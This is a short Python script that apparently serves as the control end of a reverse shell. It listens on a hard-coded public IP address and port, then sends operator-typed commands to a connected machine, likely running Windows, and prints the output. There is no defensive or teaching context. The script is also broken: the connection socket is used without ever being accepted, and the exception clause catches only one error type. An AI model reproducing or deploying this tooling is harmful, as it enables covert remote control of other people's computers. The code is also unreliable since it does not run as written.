from socket import *
import sys

serverPort = 3851
serverName = '94.242.171.204'
serverSocket = socket(AF_INET, SOCK_STREAM)
serverSocket.setsockopt(SOL_SOCKET, SO_REUSEADDR, 1)
serverSocket.bind((serverName, serverPort))
serverSocket.listen(1)
message = connectionSocket.recv(8192)
connectionSocket.send("chcp 65001".encode())
print(message)
print("When you're finished enter exit")
command = ""
while command != "exit":
    command = input("cmd> ")
    try:
        connectionSocket.send(command.encode())
        message = connectionSocket.recv(8192).decode()
        print(message)
    except ConnectionResetError or ConnectionAbortedError:
        print("Oops! Someone disconnected the connection")
        connectionSocket.close()
        raise SystemExit

connectionSocket.shutdown(SHUT_RDWR)
connectionSocket.close()